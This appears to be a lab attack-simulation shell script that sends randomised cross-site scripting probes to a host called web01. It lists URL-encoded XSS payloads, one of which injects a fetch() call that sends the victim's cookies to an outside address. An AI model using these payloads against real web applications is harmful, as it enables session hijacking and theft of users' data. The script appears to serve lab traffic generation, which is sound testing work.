#!/bin/sh
# Cross-site scripting probes against web01 (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
n=$(by_level 2 "$(rand 4 6)" "$(rand 10 14)")
step "Cross-site scripting against web01 ($n requests)"
for i in $(seq "$n"); do
    page=$(pick 1 search comment.php profile.php feedback)
    param=$(pick 1 q text name msg)
    payload=$(pick 1 "%3Cscript%3Ealert(1)%3C/script%3E" "%3Cimg%20src=x%20onerror=alert(document.cookie)%3E" \
        "javascript:alert(1)" "%3Csvg%20onload=alert(1)%3E" "%22%3E%3Cscript%3Efetch(%27//198.51.100.7/?c=%27%2Bdocument.cookie)%3C/script%3E")
    hit "/$page?$param=$payload"
    nap
done
done_attack "xss finished"
